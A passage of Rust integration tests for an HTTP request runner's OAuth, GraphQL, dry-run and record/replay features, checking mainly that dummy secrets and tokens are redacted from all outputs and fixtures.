    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let requests = server.requests();
    assert_eq!(requests.len(), 2, "{requests:?}");
    assert_eq!(requests[0].target, "/oauth/protected?manual=rt");
    assert_eq!(
        requests[0].headers.get("authorization").map(String::as_str),
        Some("Bearer manual-token-123")
    );
    assert_eq!(requests[1].target, "/oauth/protected?manual=code");
    assert_eq!(
        requests[1].headers.get("authorization").map(String::as_str),
        Some("Bearer manual-token-456")
    );
    assert!(!stdout(&out).contains(token));

    dir.write(
        "dry.http",
        &format!(
            "# @name refresh-dry\n\
# @oauth refresh_token {base}/oauth/token client_id=c refresh_token={{{{secret:oauth_dry_never_set}}}}\n\
GET {base}/oauth/protected?auto=rt\n\
###\n\
# @name code-dry\n\
# @oauth authorization_code {base}/oauth/token client_id=c code={{{{secret:oauth_dry_never_set}}}} redirect_uri=http://app.example/cb\n\
GET {base}/oauth/protected?auto=code\n\
###\n\
# @name manual-dry\n\
# @oauth authorization_code {base}/oauth/token client_id=c code={{{{secret:oauth_dry_never_set}}}} redirect_uri=http://app.example/cb\n\
GET {base}/oauth/protected?manual=1\n\
Authorization: Bearer manual-dry-token\n",
            base = base
        ),
    );
    let out = suzi_with_env(dir.path(), &["run", "dry.http", "--dry-run"], &[]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(text.contains("DRY-RUN  refresh-dry"), "{text}");
    assert!(text.contains("DRY-RUN  code-dry"), "{text}");
    assert!(text.contains("DRY-RUN  manual-dry"), "{text}");
    assert!(text.contains("  Authorization: Bearer ***\n"), "{text}");
    assert_eq!(
        text.lines()
            .filter(|line| line.trim_start().starts_with("Authorization:"))
            .count(),
        1,
        "{text}"
    );
    assert!(!text.contains(token), "{text}");
    assert_eq!(server.request_count(), 2);
}

#[test]
fn oauth_new_flow_token_failures_fail_without_sending_target() {
    let dir = TestDir::new("oauth-fail-new");
    let server = TestServer::start();
    let base = server.base();
    let secret = "newflow-secret-a1b2";
    let refresh = "newflow-refresh-b2c3";
    let code = "newflow-code-c3d4";
    let verifier = "newflow-verifier-d4e5";
    let leaks = [secret, refresh, code, verifier, "oauth-bearer-token-7c3d"];
    let cases = [
        (
            "denied",
            "OAuth token request failed with HTTP 400",
            "oauth-denied-body-marker-444",
        ),
        (
            "badjson",
            "OAuth token response is not valid JSON",
            "oauth-badjson-marker-555",
        ),
        (
            "missing",
            "OAuth token response missing `access_token`",
            "oauth-missing-marker-666",
        ),
        (
            "empty",
            "OAuth token response has empty `access_token`",
            "oauth-empty-marker-777",
        ),
    ];
    for flow in ["refresh_token", "authorization_code"] {
        for (mode, expected, marker) in cases {
            let name = format!("{flow}-{mode}");
            let file = format!("fail-{flow}-{mode}.http");
            let (oauth, query) = if flow == "refresh_token" {
                (
                    format!(
                        "# @oauth refresh_token {base}/oauth/token/{mode} client_id=client-{flow}-{mode} client_secret={{{{client_secret}}}} refresh_token={{{{refresh}}}}"
                    ),
                    "refresh={{refresh}}&secret={{client_secret}}",
                )
            } else {
                (
                    format!(
                        "# @oauth authorization_code {base}/oauth/token/{mode} client_id=client-{flow}-{mode} client_secret={{{{client_secret}}}} code={{{{code}}}} redirect_uri=http://app.example/cb code_verifier={{{{verifier}}}}"
                    ),
                    "code={{code}}&secret={{client_secret}}&verifier={{verifier}}",
                )
            };
            let src = format!(
                "@client_secret = {secret}\n\
@refresh = {refresh}\n\
@code = {code}\n\
@verifier = {verifier}\n\
# @name {name}\n\
{oauth}\n\
GET {base}/oauth/protected?{query}\n"
            );
            dir.write(&file, &src);
            let before = server.requests().len();
            let out = suzi(
                dir.path(),
                &["run", &file, "--json", "--junit", "report.xml"],
            );
            assert_eq!(
                out.status.code(),
                Some(1),
                "{name}: stdout={} stderr={}",
                stdout(&out),
                stderr(&out)
            );
            let mut leaks_with_marker = leaks.to_vec();
            leaks_with_marker.push(marker);
            assert_no_leaks(&out, &leaks_with_marker, &name);
            let junit = fs::read_to_string(dir.path().join("report.xml")).unwrap();
            assert!(junit.contains(expected), "{name}: {junit}");
            for leak in leaks_with_marker {
                assert!(
                    !junit.contains(leak),
                    "{name}: junit leaked {leak:?}: {junit}"
                );
            }
            let value = json(&out);
            let result = &value["results"][0];
            assert_eq!(result["status"], Value::Null, "{name}");
            assert!(result.get("response").is_none(), "{name}");
            assert_eq!(result["error"], expected, "{name}");
            let url = result["url"].as_str().unwrap();
            assert!(url.contains("=***"), "{name}: {url}");
            for leak in [secret, refresh, code, verifier] {
                assert!(!url.contains(leak), "url leaked sensitive data");
            }
            let requests = server.requests();
            let new: Vec<_> = requests[before..].to_vec();
            assert_eq!(new.len(), 1, "{name}: {new:?}");
            assert_eq!(new[0].target, format!("/oauth/token/{mode}"), "{name}");
        }
    }
    assert_eq!(
        server
            .requests()
            .iter()
            .filter(|r| r.target.starts_with("/oauth/protected"))
            .count(),
        0
    );
}

#[test]
fn replay_skips_new_flow_oauth_and_records_only_target_responses() {
    let dir = TestDir::new("replay-oauth-new");
    let server = TestServer::start();
    let base = server.base();
    let refresh = "replay-refresh-77a1";
    let code = "replay-code-88b2";
    let verifier = "replay-verifier-99c3";
    let secret = "replay-secret-aa44";
    let token = "oauth-bearer-token-7c3d";
    let leaks = [refresh, code, verifier, secret, token];
    let src = format!(
        "@base = {base}\n\
@client_secret = {secret}\n\
@refresh = {refresh}\n\
@code = {code}\n\
@verifier = {verifier}\n\
# @name protected-refresh\n\
# @oauth refresh_token {{{{base}}}}/oauth/token client_id=client refresh_token={{{{refresh}}}} client_secret={{{{client_secret}}}}\n\
# @assert status == 200\n\
# @assert header x-oauth-seen contains Bearer\n\
GET {{{{base}}}}/oauth/protected?flow=refresh\n\
###\n\
# @name protected-code\n\
# @oauth authorization_code {{{{base}}}}/oauth/token client_id=client code={{{{code}}}} redirect_uri=http://app.example/cb code_verifier={{{{verifier}}}} client_secret={{{{client_secret}}}}\n\
# @assert status == 200\n\
# @assert header x-oauth-seen contains Bearer\n\
GET {{{{base}}}}/oauth/protected?flow=code\n"
    );
    dir.write("oauth.http", &src);

    let record_args = ["run", "oauth.http", "--record", "fixtures", "--json"];
    let out = suzi(dir.path(), &record_args);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_no_leaks(&out, &leaks, "record");

    let fixture_dir = dir.path().join("fixtures");
    let fixtures: Vec<_> = fs::read_dir(&fixture_dir)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(fixtures.len(), 2, "expected only target response fixtures");
    let mut names = Vec::new();
    for path in &fixtures {
        let value: Value = serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap();
        let name = value["name"].as_str().unwrap().to_string();
        assert!(!name.contains("token"), "{name}");
        assert_eq!(value["method"], "GET");
        assert_eq!(value["status"], 200);
        assert!(!value.to_string().contains(token), "{value}");
        names.push(name);
    }
    names.sort();
    assert_eq!(names, ["protected-code", "protected-refresh"]);

    let requests = server.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target == "/oauth/token")
            .count(),
        2
    );
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target.starts_with("/oauth/protected"))
            .count(),
        2
    );
    let recorded = server.request_count();
    assert_eq!(recorded, 4);

    let replay_args = ["run", "oauth.http", "--replay", "fixtures", "--json"];
    let out = suzi(dir.path(), &replay_args);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_no_leaks(&out, &leaks, "replay");
    assert_eq!(server.request_count(), recorded);
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2);
    for result in results {
        assert_eq!(result["status"], 200);
        assert_eq!(result["response"]["headers"]["x-oauth-seen"], "Bearer ***");
        assert!(
            result["response"]["body"]
                .as_str()
                .unwrap()
                .contains("Bearer ***")
        );
    }

    drop(server);
    let out = suzi(dir.path(), &replay_args);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stopped server: {}",
        stderr(&out)
    );
    assert_no_leaks(&out, &leaks, "replay offline");
    assert_eq!(json(&out)["summary"]["passed"], 2);
}

#[test]
fn graphql_transforms_request_and_redacts_secret_and_capture() {
    let dir = TestDir::new("graphql");
    let server = TestServer::start();
    let secret = "gql-secret-9f3a";
    let base = server.base();
    let src = "\
@base = __BASE__
@user = u-123
# @name gql-query
# @graphql
# @graphql-variables {\"id\": \"{{user}}\", \"token\": \"{{secret:gql_secret}}\", \"n\": 2}
# @graphql-operation Run_{{op_suffix}}
# @assert status == 200
# @assert jsonpath $.parsed.query contains GetUser
# @capture answer = jsonpath $.captured
POST {{base}}/graphql

  query GetUser($id: ID!) { user(id: $id) { name } }  \n\
###
# @name use-capture
# @assert status == 200
GET {{base}}/graphql?captured={{answer}}
"
    .replace("__BASE__", &base)
    .replace("@user = u-123\n", "@user = u-123\n@op_suffix = fast\n");
    dir.write("api.http", &src);

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json"],
        &[("SUZI_SECRET_GQL_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    let err = stderr(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(!text.contains("gql-capture-1"), "{text}");
    assert!(!err.contains(secret), "{err}");
    assert!(!err.contains("gql-capture-1"), "{err}");
    assert!(text.contains("***"), "{text}");

    let requests = server.requests();
    assert_eq!(requests.len(), 2, "{requests:?}");
    let first = &requests[0];
    assert_eq!(first.method, "POST");
    assert_eq!(first.target, "/graphql");
    assert_eq!(
        first.headers.get("content-type").map(String::as_str),
        Some("application/json")
    );
    let expected_query = "query GetUser($id: ID!) { user(id: $id) { name } }";
    let expected_variables = serde_json::json!({"id": "u-123", "token": secret, "n": 2});
    let expected_body = format!(
        "{{\"query\":{},\"variables\":{},\"operationName\":{}}}",
        serde_json::to_string(expected_query).unwrap(),
        expected_variables,
        serde_json::to_string("Run_fast").unwrap()
    );
    assert_eq!(first.body, expected_body);

    let second = &requests[1];
    assert_eq!(second.method, "GET");
    assert_eq!(second.target, "/graphql?captured=gql-capture-1");

    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let results = value["results"].as_array().unwrap();
    assert_eq!(results.len(), 2);
    assert_eq!(results[0]["status"], 200);
    assert_eq!(results[0]["assertions"][0]["passed"], true);
    assert_eq!(results[0]["assertions"][1]["passed"], true);
    assert_eq!(results[1]["url"], format!("{base}/graphql?captured=***"));
    let response_body = results[0]["response"]["body"].as_str().unwrap();
    assert!(response_body.contains("***"), "{response_body}");
    assert!(!response_body.contains(secret), "{response_body}");
    assert!(!response_body.contains("gql-capture-1"), "{response_body}");
}

#[test]
fn graphql_preserves_explicit_content_type_header() {
    let dir = TestDir::new("graphql-explicit");
    let server = TestServer::start();
    dir.write(
        "api.http",
        &format!(
            "# @graphql\nPOST {}/graphql\ncontent-type: text/plain\n\nquery {{ ping }}\n",
            server.base()
        ),
    );

    let out = suzi(dir.path(), &["run", "api.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let requests = server.requests();
    assert_eq!(requests.len(), 1);
    assert_eq!(
        requests[0].headers.get("content-type").map(String::as_str),
        Some("text/plain")
    );
    assert_eq!(requests[0].body, r#"{"query":"query { ping }"}"#);
}

#[test]
fn graphql_validation_failures_happen_before_http() {
    let dir = TestDir::new("graphql-invalid");
    let server = TestServer::start();
    let secret = "gql-bad-secret-5c1d";
    let base = server.base();
    let cases = [
        (
            "badjson",
            format!(
                "# @graphql\n# @graphql-variables not-json\nPOST {base}/graphql\n\nquery {{ ping }}\n"
            ),
            "invalid @graphql-variables JSON",
        ),
        (
            "badsecretjson",
            format!(
                "# @graphql\n# @graphql-variables {{\"token\": {{{{secret:gql_bad_secret}}}},}}\nPOST {base}/graphql\n\nquery {{ ping }}\n"
            ),
            "invalid @graphql-variables JSON",
        ),
        (
            "array",
            format!(
                "# @graphql\n# @graphql-variables [1, 2]\nPOST {base}/graphql\n\nquery {{ ping }}\n"
            ),
            "@graphql-variables must be a JSON object",
        ),
        (
            "string",
            format!(
                "# @graphql\n# @graphql-variables \"x\"\nPOST {base}/graphql\n\nquery {{ ping }}\n"
            ),
            "@graphql-variables must be a JSON object",
        ),
        (
            "number",
            format!(
                "# @graphql\n# @graphql-variables 123\nPOST {base}/graphql\n\nquery {{ ping }}\n"
            ),
            "@graphql-variables must be a JSON object",
        ),
        (
            "empty-query",
            format!("@empty_q = \n# @graphql\nPOST {base}/graphql\n\n{{{{empty_q}}}}\n"),
            "empty @graphql query body",
        ),
        (
            "missing-var",
            format!(
                "# @graphql\n# @graphql-operation Missing_{{{{nope}}}}\nPOST {base}/graphql\n\nquery {{ ping }}\n"
            ),
            "missing variable `nope`",
        ),
    ];
    for (name, src, expected) in cases {
        let filename = format!("{name}.http");
        dir.write(&filename, &src);
        let out = suzi_with_env(
            dir.path(),
            &["run", &filename, "--json"],
            &[("SUZI_SECRET_GQL_BAD_SECRET", secret)],
        );
        assert_eq!(
            out.status.code(),
            Some(1),
            "{name}: stdout={} stderr={}",
            stdout(&out),
            stderr(&out)
        );
        assert_eq!(server.request_count(), 0, "{name}: sent HTTP");
        let text = stdout(&out);
        let err = stderr(&out);
        assert!(!text.contains(secret), "{name}: {text}");
        assert!(!err.contains(secret), "{name}: {err}");
        let value = json(&out);
        let result = &value["results"][0];
        assert_eq!(result["status"], Value::Null, "{name}");
        assert!(result.get("response").is_none(), "{name}");
        let error = result["error"].as_str().unwrap_or_default();
        assert!(error.contains(expected), "{name}: {error}");
    }
}

#[test]
fn graphql_parse_errors_exit_two_without_sending() {
    let dir = TestDir::new("graphql-parse");
    let server = TestServer::start();
    let cases = [
        (
            "no-graphql.http",
            "# @graphql-variables {\"a\": 1}\nGET {}/graphql\n\nquery { ping }\n",
            "@graphql-variables requires @graphql",
        ),
        (
            "empty.http",
            "# @graphql\nPOST {}/graphql\n",
            "empty @graphql query body",
        ),
        (
            "dup.http",
            "# @graphql\n# @graphql\nPOST {}/graphql\n\nquery { ping }\n",
            "duplicate @graphql directive",
        ),
    ];
    for (filename, template, expected) in cases {
        let src = template.replace("{}", &server.base());
        dir.write(filename, &src);
        let out = suzi(dir.path(), &["run", filename, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "{filename}: stdout={} stderr={}",
            stdout(&out),
            stderr(&out)
        );
        assert_eq!(server.request_count(), 0, "{filename}: sent HTTP");
        let err = stderr(&out);
        assert!(err.contains(expected), "{filename}: {err}");
        assert!(stdout(&out).is_empty(), "{filename}: {}", stdout(&out));
    }
}

#[test]
fn graphql_dry_run_shows_transformed_body_and_redacts_secret() {
    let dir = TestDir::new("graphql-dry");
    let server = TestServer::start();
    let secret = "gql-dry-secret-7e2b";
    dir.write(
        "dry.http",
        &format!(
            "# @name gql-dry\n\
# @graphql\n\
# @graphql-variables {{\"token\": \"{{{{secret:gql_dry_secret}}}}\"}}\n\
# @graphql-operation Ping\n\
POST {}/graphql\n\nquery Ping {{ ping }}\n",
            server.base()
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "dry.http", "--dry-run"],
        &[("SUZI_SECRET_GQL_DRY_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 0);
    let text = stdout(&out);
    let err = stderr(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(!err.contains(secret), "{err}");
    assert!(text.contains("DRY-RUN  gql-dry\n"), "{text}");
    assert!(text.contains("  POST "), "{text}");
    assert!(
        text.contains("  Content-Type: application/json\n"),
        "{text}"
    );
    let expected_body =
        r#"  {"query":"query Ping { ping }","variables":{"token":"***"},"operationName":"Ping"}"#;
    assert!(text.contains(expected_body), "{text}");
}

#[test]
fn record_then_replay_offline_preserves_assertions_captures_cookies_and_redaction() {
    let dir = TestDir::new("record-replay");
    let server = TestServer::start();
    let base = server.base();
    let secret = "record-secret-8f2a";
    let cookie = "cookie-secret-5a7c";
    dir.write(
        "session.http",
        &format!(
            "\
@base = {base}
# @name login
# @assert status == 200
# @capture token = jsonpath $.sid
POST {{{{base}}}}/session-login?key={{{{secret:api_key}}}}
Content-Type: application/json

{{}}
###
# @name me
# @assert status == 200
# @assert jsonpath $.authorized == true
GET {{{{base}}}}/session-me?token={{{{token}}}}
"
        ),
    );
    let record_args = ["run", "session.http", "--record", "fixtures", "--json"];
    let out = suzi_with_env(dir.path(), &record_args, &[("SUZI_SECRET_API_KEY", secret)]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!stdout(&out).contains(secret));
    assert!(!stdout(&out).contains(cookie));
    assert!(!stderr(&out).contains(secret));
    assert!(!stderr(&out).contains(cookie));

    let fixture_dir = dir.path().join("fixtures");
    let read_fixtures = || -> BTreeMap<String, Vec<u8>> {
        let mut fixtures = BTreeMap::new();
        for entry in fs::read_dir(&fixture_dir).unwrap() {
            let entry = entry.unwrap();
            let name = entry.file_name().to_string_lossy().into_owned();
            assert!(name.ends_with(".json"), "{name}");
            assert!(!name.contains('/') && !name.contains('\\'), "{name}");
            assert!(!name.contains(".."), "{name}");
            assert!(!name.starts_with('.'), "{name}");
            fixtures.insert(name, fs::read(entry.path()).unwrap());
        }
        fixtures
    };
    let first = read_fixtures();
    assert_eq!(first.len(), 2);
    let mut parsed: BTreeMap<String, Value> = BTreeMap::new();
    for bytes in first.values() {
        let value: Value = serde_json::from_slice(bytes).unwrap();
        assert_eq!(value["file"], "session.http");
        assert_eq!(value["status"], 200);
        assert!(value["url"].as_str().unwrap().starts_with(&base));
        assert!(value["headers"].is_object());
        assert!(value["body"].is_string());
        parsed.insert(value["name"].as_str().unwrap().to_string(), value);
    }
    let login = &parsed["login"];
    assert_eq!(login["method"], "POST");
    let set_cookie = login["headers"]["set-cookie"].as_str().unwrap();
    let placeholder = &set_cookie[4..4 + cookie.len()];
    assert!(placeholder.starts_with("REDACTED"), "{set_cookie}");
    assert!(login["body"].as_str().unwrap().contains(placeholder));
    assert_eq!(set_cookie, format!("sid={placeholder}; Path=/; HttpOnly"));
    assert!(
        parsed["me"]["url"]
            .as_str()
            .unwrap()
            .ends_with(&format!("?token={placeholder}"))
    );
    for bytes in first.values() {
        let text = String::from_utf8_lossy(bytes);
        assert!(!text.contains(secret) && !text.contains(cookie), "{text}");
    }
    assert_eq!(parsed["me"]["method"], "GET");

    let out = suzi_with_env(dir.path(), &record_args, &[("SUZI_SECRET_API_KEY", secret)]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(first, read_fixtures());

    let recorded = server.request_count();
    let replay_args = ["run", "session.http", "--replay", "fixtures", "--json"];
    let out = suzi_with_env(dir.path(), &replay_args, &[("SUZI_SECRET_API_KEY", secret)]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), recorded);
    let text = stdout(&out);
    let err = stderr(&out);
    for leaked in [secret, cookie] {
        assert!(!text.contains(leaked), "replay leaked sensitive data");
        assert!(!err.contains(leaked), "replay leaked sensitive data");
    }
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results[0]["name"], "login");
    assert_eq!(results[0]["status"], 200);
    assert_eq!(results[0]["duration_ms"], 0);
    assert!(results[0]["url"].as_str().unwrap().contains("key=***"));
    assert_eq!(
        results[0]["response"]["headers"]["set-cookie"],
        "sid=***; Path=/; HttpOnly"
    );
    assert!(
        results[0]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("\"sid\":\"***\"")
    );
    let me = &results[1];
    assert_eq!(me["name"], "me");
    assert_eq!(me["status"], 200);
    assert_eq!(me["duration_ms"], 0);
    assert!(me["url"].as_str().unwrap().contains("token=***"));
    assert!(
        me["assertions"]
            .as_array()
            .unwrap()
            .iter()
            .all(|a| a["passed"] == true)
    );
    assert!(
        me["response"]["body"]
            .as_str()
            .unwrap()
            .contains("\"authorized\":true")
    );
    assert!(me["response"]["body"].as_str().unwrap().contains("sid=***"));
    assert!(
        me["response"]["headers"]["x-session-seen"]
            .as_str()
            .unwrap()
            .contains("sid=***")
    );

    drop(server);
    let out = suzi_with_env(dir.path(), &replay_args, &[("SUZI_SECRET_API_KEY", secret)]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stopped server: {}",
        stderr(&out)
    );
    assert!(!stdout(&out).contains(secret));
    assert!(!stdout(&out).contains(cookie));
}

#[test]
fn replay_missing_and_malformed_fixtures_are_per_request_errors() {
    let dir = TestDir::new("replay-errors");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "two.http",
        &format!(
            "# @name one\n# @assert status == 200\nGET {base}/status/200\n\
###\n# @name two\n# @assert status == 200\nGET {base}/status/200\n"
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "two.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let fixture_dir = dir.path().join("fixtures");
    let mut by_name: BTreeMap<String, PathBuf> = BTreeMap::new();
    for entry in fs::read_dir(&fixture_dir).unwrap() {
        let path = entry.unwrap().path();
        let value: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
        by_name.insert(value["name"].as_str().unwrap().to_string(), path);
    }
    assert_eq!(by_name.len(), 2);
    let one_path = by_name["one"].clone();
    let one_bytes = fs::read(&one_path).unwrap();
    let before = server.request_count();

    fs::remove_file(&one_path).unwrap();
    let out = suzi(
        dir.path(),
        &["run", "two.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    let missing = &doc["results"][0];
    assert_eq!(missing["name"], "one");
    assert_eq!(missing["status"], Value::Null);
    assert!(missing.get("response").is_none());
    let err = missing["error"].as_str().unwrap();
    assert!(err.contains("failed to read fixture"), "{err}");
    assert!(err.contains("fixtures/"), "{err}");
    assert!(
        err.contains(one_path.file_name().unwrap().to_str().unwrap()),
        "{err}"
    );
    let valid = &doc["results"][1];
    assert_eq!(valid["name"], "two");
    assert_eq!(valid["status"], 200);
    assert_eq!(valid["assertions"][0]["passed"], true);
    assert_eq!(server.request_count(), before);

    fs::write(&one_path, &one_bytes).unwrap();
    let two_path = by_name["two"].clone();
    fs::write(&two_path, "{not json").unwrap();
    let out = suzi(
        dir.path(),
        &[
            "run",
            "two.http",
            "--replay",
            "fixtures",
            "--json",
            "--error-json",
        ],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    let valid = &doc["results"][0];
    assert_eq!(valid["name"], "one");
    assert_eq!(valid["status"], 200);
    assert_eq!(valid["assertions"][0]["passed"], true);
    let corrupt = &doc["results"][1];
    assert_eq!(corrupt["name"], "two");
    assert_eq!(corrupt["status"], Value::Null);
    let err = corrupt["error"].as_str().unwrap();
    assert!(err.contains("failed to parse fixture"), "{err}");
    assert!(err.contains("fixtures/"), "{err}");
    assert!(
        err.contains(two_path.file_name().unwrap().to_str().unwrap()),
        "{err}"
    );
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1, "{}", stderr(&out));
    assert_eq!(envelopes[0]["error"]["code"], "config");
    assert_eq!(envelopes[0]["error"]["context"]["request"], "two");
    let context_file = envelopes[0]["error"]["context"]["file"]
        .as_str()
        .unwrap_or_else(|| panic!("{}", stderr(&out)));
    assert!(context_file.contains("fixtures/"), "{context_file}");
    assert!(
        context_file.contains(two_path.file_name().unwrap().to_str().unwrap()),
        "{context_file}"
    );
    assert_eq!(server.request_count(), before);
}

#[test]
fn record_and_replay_reject_duplicate_fixture_keys() {
    let dir = TestDir::new("fixture-duplicates");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "dup.http",
        &format!("# @name dup\nGET {base}/status/200\n###\n# @name dup\nGET {base}/status/201\n"),
    );
    fs::create_dir_all(dir.path().join("fixtures")).unwrap();
    for (label, args) in [
        ("record", ["run", "dup.http", "--record", "recorded"]),
        ("replay", ["run", "dup.http", "--replay", "fixtures"]),
    ] {
        let out = suzi(dir.path(), &args);
        assert_eq!(out.status.code(), Some(2), "{label}: {}", stderr(&out));
        assert!(stdout(&out).is_empty(), "{label}: {}", stdout(&out));
        let err = stderr(&out);
        assert!(err.contains("duplicate fixture key"), "{label}: {err}");
        assert!(err.contains("dup.http"), "{label}: {err}");
        assert!(err.contains("dup"), "{label}: {err}");
        assert_eq!(server.request_count(), 0, "{label}: sent HTTP");
    }
}

#[test]
fn fixture_flag_conflicts_and_directory_errors_exit_2() {
    let dir = TestDir::new("fixture-conflicts");
    let server = TestServer::start();
    let base = server.base();
    dir.write("ok.http", &format!("# @name ping\nGET {base}/status/200\n"));
    dir.write("notdir", "x");

    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--record", "a", "--replay", "b", "--json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty());
    let err = stderr(&out);
    assert!(
        err.contains("--record") && err.contains("--replay"),
        "{err}"
    );
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--replay", "a", "--dry-run"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty());
    let err = stderr(&out);
    assert!(
        err.contains("--replay") && err.contains("--dry-run"),
        "{err}"
    );
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--replay", "missing", "--json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty());
    let err = stderr(&out);
    assert!(err.contains("fixture directory not found"), "{err}");
    assert!(err.contains("missing"), "{err}");
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--replay", "notdir", "--json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty());
    let err = stderr(&out);
    assert!(
        err.contains("fixture directory is not a directory"),
        "{err}"
    );
    assert!(err.contains("notdir"), "{err}");
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--record", "notdir", "--json"],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stdout(&out).is_empty());
    let err = stderr(&out);
    assert!(err.contains("failed to create fixture directory"), "{err}");
    assert!(err.contains("notdir"), "{err}");
    assert_eq!(server.request_count(), 0);

    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 1);
    let fixture_dir = dir.path().join("fixtures");
    let fixture_path = fs::read_dir(&fixture_dir)
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    fs::remove_file(&fixture_path).unwrap();
    fs::create_dir(&fixture_path).unwrap();
    let out = suzi(
        dir.path(),
        &["run", "ok.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stdout(&out).is_empty());
    let err = stderr(&out);
    assert!(err.contains("failed to write fixture"), "{err}");
    assert!(
        err.contains(fixture_path.file_name().unwrap().to_str().unwrap()),
        "{err}"
    );
    assert_eq!(server.request_count(), 2);
    assert_eq!(fs::read_dir(&fixture_dir).unwrap().count(), 1);
}

#[test]
fn replay_skips_oauth_token_acquisition_and_records_only_target_responses() {
    let dir = TestDir::new("replay-oauth");
    let server = TestServer::start();
    let base = server.base();
    let secret = "oauth-replay-secret-3d1c";
    let token = "oauth-bearer-token-7c3d";
    dir.write(
        "oauth.http",
        &format!(
            "\
@base = {base}
# @name protected
# @oauth client_credentials {{{{base}}}}/oauth/token client_id=client client_secret={{{{secret:oauth_replay_secret}}}}
# @assert status == 200
# @assert header x-oauth-seen contains Bearer
# @assert jsonpath $.data.id == u1
GET {{{{base}}}}/oauth/protected?n=1
"
        ),
    );
    let record_args = ["run", "oauth.http", "--record", "fixtures", "--json"];
    let out = suzi_with_env(
        dir.path(),
        &record_args,
        &[("SUZI_SECRET_OAUTH_REPLAY_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!stdout(&out).contains(secret));
    assert!(!stdout(&out).contains(token));
    assert!(!stderr(&out).contains(secret));
    assert!(!stderr(&out).contains(token));

    let fixture_dir = dir.path().join("fixtures");
    let fixtures: Vec<_> = fs::read_dir(&fixture_dir)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(fixtures.len(), 1);
    let value: Value = serde_json::from_str(&fs::read_to_string(&fixtures[0]).unwrap()).unwrap();
    assert_eq!(value["name"], "protected");
    assert_eq!(value["method"], "GET");
    assert_eq!(value["status"], 200);
    assert!(!value.to_string().contains(token), "{value}");

    let requests = server.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target == "/oauth/token")
            .count(),
        1
    );
    assert_eq!(
        requests
            .iter()
            .filter(|r| r.target.starts_with("/oauth/protected"))
            .count(),
        1
    );
    let recorded = server.request_count();

    let replay_args = ["run", "oauth.http", "--replay", "fixtures", "--json"];
    let out = suzi_with_env(
        dir.path(),
        &replay_args,
        &[("SUZI_SECRET_OAUTH_REPLAY_SECRET", secret)],
    );
